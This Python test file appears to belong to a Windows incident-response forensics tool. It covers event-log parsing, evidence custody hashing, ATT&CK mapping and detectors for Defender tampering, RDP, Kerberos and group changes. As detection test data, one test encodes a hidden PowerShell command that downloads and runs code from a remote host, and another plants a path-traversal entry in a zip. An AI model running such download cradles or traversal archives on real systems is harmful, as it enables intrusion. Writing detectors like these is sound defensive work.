    (dst / "manifest.json").write_text(json.dumps(m, indent=2))
    return dst


class TestEventSchemaV28:
    def test_new_keys_are_part_of_every_row(self):
        for k in ("record_id", "provider", "status", "encryption_type", "properties", "target_file"):
            assert k in _EVENT_KEYS

    def test_native_rows_keep_the_record_number_as_an_int(self, tmp_path):
        f = tmp_path / "events.json"
        f.write_text(json.dumps([{"ts": "2026-05-02T09:30:00Z", "event_id": 4624, "record_id": "51213"},
                                 {"ts": "2026-05-02T09:31:00Z", "event_id": 4624}]))
        rows = _norm_events(f)
        assert rows[0]["record_id"] == 51213 and rows[1]["record_id"] == ""

    def test_get_winevent_and_evtxecmd_exports_carry_it_too(self, tmp_path):
        j = tmp_path / "winevent.json"
        j.write_text(json.dumps([{"Id": 4624, "TimeCreated": "2026-05-02T09:30:00Z", "LogName": "Security",
                                  "RecordId": 777, "ProviderName": "Microsoft-Windows-Security-Auditing",
                                  "Message": "An account was successfully logged on."}]))
        c = tmp_path / "evtxecmd.csv"
        c.write_text("TimeCreated,EventId,Channel,RecordNumber,Provider\n"
                     "2026-05-02T09:30:00Z,4624,Security,888,Microsoft-Windows-Security-Auditing\n")
        assert _norm_events(j)[0]["record_id"] == 777
        assert _norm_events(j)[0]["provider"] == "Microsoft-Windows-Security-Auditing"
        assert _norm_events(c)[0]["record_id"] == 888


class TestSourceReferences:
    def test_with_a_raw_export_the_row_points_at_the_file(self):
        raw = [{"channel": "Security", "name": "evtx/Security.evtx", "sha256": "AB" * 32}]
        rows = [_row(channel="Security", event_id=4624, record_id=51213), _row(channel="Security", event_id=4624)]
        assert _sources.annotate(rows, raw, "DB-02") == 1
        assert rows[0]["source"] == "Security.evtx #51213" and rows[0]["source_file"] == "evtx/Security.evtx"
        assert rows[0]["source_sha256"] == "AB" * 32
        assert rows[0]["reproduce"] == ("Get-WinEvent -Path '.\\evtx\\Security.evtx' -FilterXPath "
                                        "'*[System[EventRecordID=51213]]'")
        assert "source" not in rows[1]          # no record number: no reference, never an invented one

    def test_without_one_it_names_the_live_log_and_says_so(self):
        rows = [_row(channel="System", event_id=7045, record_id=2140)]
        _sources.annotate(rows, [{"channel": "Security", "name": "evtx/Security.evtx", "sha256": "x",
                                  "error": ""}], "DB-02")
        assert rows[0]["source"] == "System log #2140" and rows[0]["source_file"] == ""
        assert "-LogName 'System'" in rows[0]["reproduce"] and "on DB-02, while the record is still" in rows[0]["reproduce"]

    def test_a_failed_export_is_never_cited(self):
        raw = [{"channel": "Security", "name": "evtx/Security.evtx", "sha256": "", "error": "access denied"}]
        rows = [_row(channel="Security", event_id=4624, record_id=5)]
        _sources.annotate(rows, raw)
        assert rows[0]["source"] == "Security log #5"

    def test_the_sample_case_cites_records_in_attack_evidence(self):
        ev, _ = load_package(f"{CASE_DIR}/db-02")
        assert all(e.get("source") for e in ev.events if e.get("record_id") != "")
        lines = [x for t in map_attack(ev)["techniques"] for x in t["evidence"]]
        assert any("[Security log #" in x or "[System log #" in x for x in lines)

    def test_event_source_finds_one_record_and_how_to_see_it_again(self):
        ev, _ = load_package(f"{CASE_DIR}/db-02")
        target = next(e for e in ev.events if e["event_id"] == 4624)
        r = event_source(ev, target["record_id"], "Security")
        assert r["count"] == 1 and r["items"][0]["event_id"] == 4624
        assert "EventRecordID=" + str(target["record_id"]) in r["items"][0]["reproduce"]
        miss = event_source(ev, 1, "Security")
        assert miss["count"] == 0 and "no collected event" in miss["note"]

    def test_the_offline_planner_routes_record_questions(self):
        ev, _ = load_package(f"{CASE_DIR}/db-02")
        rid = next(e for e in ev.events if e["event_id"] == 4624)["record_id"]
        a = OfflinePlanner().investigate(f"Where did record {rid} come from?", ev)
        assert [c.name for c in a.tool_calls] == ["event_source"] and f"record {rid}" in a.text


class TestRawLogsInThePackage:
    def test_raw_evtx_is_custody_checked_and_cited(self, tmp_path):
        pkg = _pkg_with_raw(tmp_path)
        assert verify_package(pkg)["ok"]
        ev, m = load_package(pkg)
        sec = [e for e in ev.events if e.get("channel") == "Security" and e.get("record_id") != ""]
        assert sec and all(e["source"].startswith("Security.evtx #") for e in sec)
        assert all(e["source_sha256"] == m["raw_logs"][0]["sha256"] for e in sec)
        # System rows have no raw export here, so they still cite the live log
        assert any(e.get("source", "").startswith("System log #") for e in ev.events)

    def test_a_changed_raw_log_fails_custody_and_blocks_analysis(self, tmp_path):
        pkg = _pkg_with_raw(tmp_path)
        (pkg / "evtx" / "Security.evtx").write_bytes(b"tampered")
        v = verify_package(pkg)
        assert not v["ok"] and [f["name"] for f in v["files"] if not f["ok"]] == ["evtx/Security.evtx"]
        with pytest.raises(ValueError, match="evtx/Security.evtx"):
            load_package(pkg)

    def test_a_windows_powershell_zip_with_backslash_names_extracts_into_folders(self, tmp_path):
        pkg = _pkg_with_raw(tmp_path)
        z = tmp_path / "IR-2026-045_db-02.zip"
        with _zipfile.ZipFile(z, "w") as out:
            for f in sorted(pkg.rglob("*")):
                if f.is_file():
                    out.write(f, str(f.relative_to(pkg)).replace("/", "\\"))   # PS 5.1 style
            out.writestr("..\\escape.txt", "must never land outside the package")
        assert verify_package(z)["ok"]
        ev, _ = load_package(z)
        assert any(e.get("source", "").startswith("Security.evtx #") for e in ev.events)
        assert not (tmp_path / "escape.txt").exists()

    def test_the_report_documents_the_method_and_the_raw_logs(self, tmp_path):
        ev, _ = load_package(_pkg_with_raw(tmp_path))
        page = _render_html([], ev, map_attack(ev))
        assert "Evidence sources and method" in page and "Invoke-AfaCollect.ps1 2.17.0" in page
        assert "evtx/Security.evtx" in page and "matches the hash taken on the target" in page


class TestLogClearChannel:
    def test_only_the_security_and_system_logs_can_be_cleared(self):
        assert is_log_clear(_row(event_id=1102, channel="Security"))
        assert is_log_clear(_row(event_id=104, channel="System"))
        assert is_log_clear(_row(event_id=1102, channel=""))        # older exports without a channel
        assert not is_log_clear(_row(event_id=1102, channel="Microsoft-Windows-TerminalServices-RDPClient/Operational"))
        assert not is_log_clear(_row(event_id=104, channel="Security"))

    def test_an_rdp_client_1102_is_not_a_cleared_log(self):
        rdp = _row(ts="2026-05-02T09:40:00Z", event_id=1102, process="mstsc.exe", net_address="192.0.2.12",
                   channel="Microsoft-Windows-TerminalServices-RDPClient/Operational",
                   detail="The client has initiated a multi-transport connection to the server 192.0.2.12")
        ev = Evidence(events=[rdp])
        assert detect_antiforensics(ev)["log_clear_count"] == 0
        assert "T1070.001" not in {t["id"] for t in map_attack(ev)["techniques"]}


DEF_LOG = "Microsoft-Windows-Windows Defender/Operational"


class TestDefenderDetections:
    def _ev(self):
        return Evidence(events=[
            _row(ts="2026-05-02T09:12:00Z", event_id=1116, channel=DEF_LOG, target_info="HackTool:Win64/Mimikatz",
                 cmdline="file:_C:\\Users\\Public\\m.exe", process="explorer.exe", user="CORP\\jdoe",
                 detail="Microsoft Defender detected HackTool:Win64/Mimikatz (High)", record_id=901, source="x #901"),
            _row(ts="2026-05-02T09:14:00Z", event_id=5001, channel=DEF_LOG,
                 detail="Microsoft Defender real-time protection was turned off"),
            _row(ts="2026-05-02T09:15:00Z", event_id=5007, channel=DEF_LOG,
                 target_info="HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public = 0x0",
                 detail="Microsoft Defender configuration changed: HKLM\\SOFTWARE\\Microsoft\\Windows Defender"
                        "\\Exclusions\\Paths\\C:\\Users\\Public = 0x0 (an exclusion)")])

    def test_detections_protection_off_and_exclusions(self):
        r = defender_detections(self._ev())
        assert r["present"] and r["count"] == 1 and r["items"][0]["threat"] == "HackTool:Win64/Mimikatz"
        assert r["items"][0]["ref"] == "x #901"
        assert len(r["protection_off"]) == 1 and len(r["exclusions"]) == 1

    def test_defender_tampering_maps_to_t1562_001_from_its_own_log(self):
        tech = {t["id"]: t for t in map_attack(self._ev())["techniques"]}
        assert "T1562.001" in tech
        assert any("real-time protection" in x for x in tech["T1562.001"]["evidence"])
        assert any("Exclusions" in x for x in tech["T1562.001"]["evidence"])

    def test_quiet_and_honest_without_the_log(self):
        absent = Evidence(coverage={"events": [{"log": DEF_LOG, "event_id": 1116, "error": "log not found on this host"}]})
        r = defender_detections(absent)
        assert r["count"] == 0 and r["state"] == "absent" and "not a clean result" in r["note"]
        assert "T1562.001" not in {t["id"] for t in map_attack(Evidence())["techniques"]}
        assert defender_detections(Evidence())["state"] == "unknown"


class TestInboundRdp:
    def test_both_destination_logs_become_one_session_list(self):
        ev = Evidence(events=[
            _row(ts="2026-05-02T09:40:01Z", event_id=1149, user="admin", target_domain="CORP", src_ip="192.0.2.11",
                 channel="Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational"),
            _row(ts="2026-05-02T09:40:03Z", event_id=21, user="CORP\\admin", src_ip="192.0.2.11", logon_id="2",
                 channel="Microsoft-Windows-TerminalServices-LocalSessionManager/Operational"),
            _row(ts="2026-05-02T09:41:00Z", event_id=21, channel="Security")])   # same id, other log: ignored
        r = inbound_rdp(ev)
        assert r["count"] == 2 and r["sources"] == ["192.0.2.11"] and r["accounts"] == ["CORP\\admin"]
        assert [i["kind"] for i in r["items"]] == ["authenticated", "session logon"]

    def test_not_collected_is_not_none(self):
        r = inbound_rdp(Evidence())
        assert r["count"] == 0 and "not collected" in r["note"]


class TestGroupChanges:
    def test_privileged_by_sid_rid_or_name_and_the_rest(self):
        ev = Evidence(events=[
            _row(ts="2026-05-02T09:52:00Z", event_id=4728, user="svc_backup", target_info="Domain Admins",
                 properties="TargetSid=S-1-5-21-1-2-3-512", subject_user="admin"),
            _row(ts="2026-05-02T09:53:00Z", event_id=4732, user="svc_backup", target_info="Sicherungs-Operatoren",
                 properties="TargetSid=S-1-5-32-551"),
            _row(ts="2026-05-02T09:54:00Z", event_id=4732, user="jdoe", target_info="Helpdesk",
                 properties="TargetSid=S-1-5-21-1-2-3-1201"),
            _row(ts="2026-05-02T09:55:00Z", event_id=4724, user="svc_sql", target_domain="CORP", subject_user="admin"),
            _row(ts="2026-05-02T09:56:00Z", event_id=4738, user="svc_sql", target_domain="CORP",
                 properties="PasswordLastSet=5/2/2026 9:55:58 AM")])
        r = group_changes(ev)
        priv = {a["group"]: a["basis"] for a in r["privileged_adds"]}
        assert priv == {"Domain Admins": "well-known RID 512 (Domain Admins)",
                        "Sicherungs-Operatoren": "well-known SID S-1-5-32-551 (Backup Operators)"}
        assert [a["group"] for a in r["group_adds"] if not a["privileged"]] == ["Helpdesk"]
        assert r["password_resets"][0]["account"] == "CORP\\svc_sql" and r["password_resets"][0]["by"] == "admin"
        assert r["account_changes"][0]["changed"].startswith("PasswordLastSet=")


class TestDcAuthentication:
    def test_rc4_tickets_and_failures_are_stated_with_their_meaning(self):
        ev = Evidence(events=[
            _row(ts="2026-05-02T09:58:00Z", event_id=4769, channel="Security", user="svc_backup@CORP.EXAMPLE",
                 target_info="svc_sql", encryption_type="0x17", status="0x0", src_ip="192.0.2.12"),
            _row(ts="2026-05-02T09:58:05Z", event_id=4769, channel="Security", user="svc_backup@CORP.EXAMPLE",
                 target_info="cifs", encryption_type="0x12", status="0x0", src_ip="192.0.2.12"),
            _row(ts="2026-05-02T09:59:00Z", event_id=4771, channel="Security", user="admin", status="0x18",
                 src_ip="192.0.2.50"),
            _row(ts="2026-05-02T10:00:00Z", event_id=4776, channel="Security", user="admin", status="0xc000006a",
                 src_host="WEB-01")])
        r = dc_authentication(ev)
        assert r["count"] == 4
        assert [x["service"] for x in r["rc4_service_tickets"]] == ["svc_sql"]
        assert {f["meaning"] for f in r["failures"]} == {"wrong password"}
        acct = next(a for a in r["accounts"] if a["account"] == "svc_backup@CORP.EXAMPLE")
        assert acct["service_tickets"] == 2 and acct["rc4_service_tickets"] == 1

    def test_a_member_server_says_why_there_is_nothing(self):
        ev = Evidence(coverage={"events": [{"log": "Security", "event_id": 4769, "error": ""}]})
        r = dc_authentication(ev)
        assert r["count"] == 0 and "domain controllers write these" in r["note"]


class TestDirectoryChanges:
    def test_replication_rights_and_gpo_changes(self):
        ev = Evidence(events=[
            _row(ts="2026-05-02T10:01:00Z", event_id=4662, subject_user="svc_backup", target_info="%{dc}",
                 properties="%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}"),
            _row(ts="2026-05-02T10:02:00Z", event_id=4662, subject_user="admin", target_info="%{x}", properties="%%7688"),
            _row(ts="2026-05-02T10:03:00Z", event_id=5136, subject_user="svc_backup",
                 target_info="CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=corp,DC=example",
                 properties="Value Added versionNumber=65538 (class groupPolicyContainer)")])
        r = directory_changes(ev)
        assert [a["replication_rights"] for a in r["replication_requests"]] == [["DS-Replication-Get-Changes-All"]]
        assert len(r["object_access"]) == 2 and len(r["gpo_changes"]) == 1


class TestShareAccess:
    def test_kept_rows_and_the_counts_past_the_cap(self):
        ev = Evidence(
            events=[_row(ts=f"2026-05-02T10:1{i}:00Z", event_id=5145, user="svc_backup", src_ip="192.0.2.11",
                         target_info="\\\\*\\Finance", target_file=f"Q3\\file{i}.xlsx") for i in range(3)],
            coverage={"events": [{"log": "Security", "event_id": 5145, "error": "",
                                  "repeats": [{"account": "svc_backup", "src_ip": "192.0.2.11",
                                               "share": "\\\\*\\Finance", "count": 4200}]}]})
        r = share_access(ev)
        assert r["count"] == 1
        g = r["items"][0]
        assert g["kept"] == 3 and g["counted_past_cap"] == 4200 and g["total"] == 4203 and g["file_count"] == 3


class TestPowerShellEngine:
    def test_encoded_and_hidden_engine_starts_are_called_out_and_decoded(self):
        blob = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.5/a')"
                                .encode("utf-16-le")).decode()
        ev = Evidence(events=[
            _row(ts="2026-05-02T09:20:00Z", event_id=400, channel="Windows PowerShell",
                 cmdline=f"powershell.exe -nop -w hidden -enc {blob}", process="powershell.exe"),
            _row(ts="2026-05-02T09:25:00Z", event_id=400, channel="Windows PowerShell",
                 cmdline="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", process="powershell.exe")])
        r = powershell_engine(ev)
        assert r["count"] == 2 and len(r["notable"]) == 1
        assert "DownloadString" in r["notable"][0]["decoded"] and "hidden window" in r["notable"][0]["flags"]


class TestV28Registry:
    def test_new_tools_are_registered_and_dispatch(self):
        for n in ("event_source", "defender_detections", "inbound_rdp", "group_changes", "dc_authentication",
                  "directory_changes", "share_access", "powershell_engine"):
            assert n in tool_names()
            if n != "event_source":
                assert "error" not in _dispatch(n, {}, Evidence())
        assert "error" not in _dispatch("event_source", {"record_id": 5}, Evidence())

    def test_case_event_source_names_the_host_and_package(self):
        from afa.case_tools import case_dispatch
        from afa.correlate import open_case
        case = open_case(CASE_DIR)
        ev, _ = load_package(f"{CASE_DIR}/dc-01")
        rid = next(e for e in ev.events if e["event_id"] == 4624)["record_id"]
        r = case_dispatch("case_event_source", {"record_id": rid, "host": "dc-01"}, case)
        assert r["count"] == 1 and r["items"][0]["host"] == "DC-01" and r["items"][0]["package"]
        assert "error" in case_dispatch("case_event_source", {"record_id": rid, "host": "FS-99"}, case)


class TestEvidenceRegister:
    def test_intake_chains_every_file_and_records_package_custody(self, tmp_path):
        exp = tmp_path / "fortigate-vpn.csv"
        exp.write_text("date,user,remip\n2026-05-01,svc_backup,198.51.100.7\n")
        reg = tmp_path / "register.jsonl"
        a = _intake([exp], reg, "IR-2026-045", "J. Admin (customer IT)", "SFTP")
        b = _intake([f"{CASE_DIR}/db-02"], reg, "IR-2026-045", "J. Admin (customer IT)", "SFTP")
        assert a[0]["sha256"] == _sha(exp.read_bytes()) and a[0]["prev_sha256"] == "0" * 64
        assert b[0]["prev_sha256"] == a[-1]["entry_sha256"] and b[-1]["seq"] == len(a) + len(b)
        assert b[0]["package_custody"]["ok"] and b[0]["package_custody"]["host"] == "DB-02"
        assert _reg_verify(reg, rehash=True)["ok"]

    def test_an_edited_entry_or_a_changed_file_is_caught(self, tmp_path):
        exp = tmp_path / "esxi-hostd.log"
        exp.write_text("2026-05-01T22:00:00Z hostd: SSH access has been enabled\n")
        reg = tmp_path / "register.jsonl"
        _intake([exp], reg, received_from="customer")
        _intake([exp], reg, received_from="customer")
        lines = reg.read_text().splitlines()
        e = json.loads(lines[0])
        e["received_from"] = "someone else"
        lines[0] = json.dumps(e, sort_keys=True)
        reg.write_text("\n".join(lines) + "\n")
        bad = _reg_verify(reg)
        assert not bad["ok"] and any("entry 1" in p for p in bad["chain_problems"])
        reg2 = tmp_path / "r2.jsonl"
        _intake([exp], reg2)
        exp.write_text("changed after intake\n")
        r = _reg_verify(reg2, rehash=True)
        assert not r["ok"] and r["files_changed"] == [str(exp.resolve())]

    def test_cli_intake_and_verify(self, tmp_path):
        from typer.testing import CliRunner
        from afa.cli import app
        exp = tmp_path / "vpn.csv"
        exp.write_text("x\n")
        reg = tmp_path / "reg.jsonl"
        r = CliRunner().invoke(app, ["intake", str(exp), "--register", str(reg), "--case", "IR-1", "--from", "IT"])
        assert r.exit_code == 0 and "1 file(s) recorded" in r.output
        ok = CliRunner().invoke(app, ["register-verify", "--register", str(reg), "--rehash"])
        assert ok.exit_code == 0 and "register intact" in ok.output


class TestCollectorV28:
    PS = Path("collector/Invoke-AfaCollect.ps1")

    def test_raw_logs_are_exported_hashed_on_both_ends_and_the_stage_removed(self):
        t = self.PS.read_text(encoding="utf-8")
        assert "[switch]$NoRawLogs" in t and "wevtutil.exe epl" in t and "-replace '/', '%4'" in t
        assert "Copy-Item -FromSession $session" in t and "source_sha256" in t
        assert "$stage -match '\\\\Temp\\\\AFA-[0-9a-f]{12}$'" in t      # only its own folder is ever removed
        assert "raw_logs = @($raw.entries)" in t and "raw = $true" in t

    def test_parallel_fan_out_and_the_recorded_method(self):
        t = self.PS.read_text(encoding="utf-8")
        assert "[int]$ThrottleLimit = 16" in t and "-AsJob" in t and "ChildJobs" in t
        assert "collector_sha256 = $CollectorSha256" in t and "parameters = $Parameters" in t

    def test_every_row_carries_its_record_number(self):
        t = self.PS.read_text(encoding="utf-8")
        assert "$r.record_id = [long]$evt.RecordId" in t
